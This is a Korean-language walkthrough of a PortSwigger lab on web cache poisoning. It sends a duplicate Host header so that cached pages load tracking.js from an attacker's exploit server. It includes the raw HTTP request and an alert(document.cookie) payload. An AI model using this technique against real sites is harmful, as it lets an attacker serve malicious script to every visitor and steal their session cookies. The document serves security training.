# 모호한 요청을 이용한 웹 캐시 포이즈닝

- 원문: [Lab](https://portswigger.net/web-security/host-header/exploiting/lab-host-header-web-cache-poisoning-via-ambiguous-requests)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

모호한 요청으로 웹 캐시 포이즈닝.

## 풀이

Host 헤더는 검증되지만, **두 번째 Host 헤더**는 라우팅/검증에서 무시되면서 그 값이 `tracking.js` import의 절대 URL에 반영된다.

1. 홈 `GET /`를 Repeater로 보내고, cache-buster 쿼리(`?cb=123`)를 추가한다.
2. 두 번째 Host 헤더를 임의 값으로 추가하면 검증은 통과하고, 그 값이 `/resources/js/tracking.js`를 불러오는 절대 URL에 반영됨을 확인한다.
3. 두 번째 Host를 제거하고 같은 cache-buster로 재전송해도 캐시된 (오염된) 응답이 반환됨을 확인한다.
4. 익스플로잇 서버에 `/resources/js/tracking.js` 파일로 `alert(document.cookie)`를 저장한다.
5. cache-buster를 빼고 두 번째 Host를 익스플로잇 서버로 지정해 전송, 반영 + `X-Cache: hit`가 될 때까지 반복해 정식 캐시를 오염시킨다.

```
GET / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Host: YOUR-EXPLOIT-SERVER-ID.exploit-server.net
```

## 포인트

- 모호한 중복 Host 요청: 검증은 첫 Host로, 리소스 URL 생성은 둘째 Host로 → 둘째 값으로 캐시 오염.
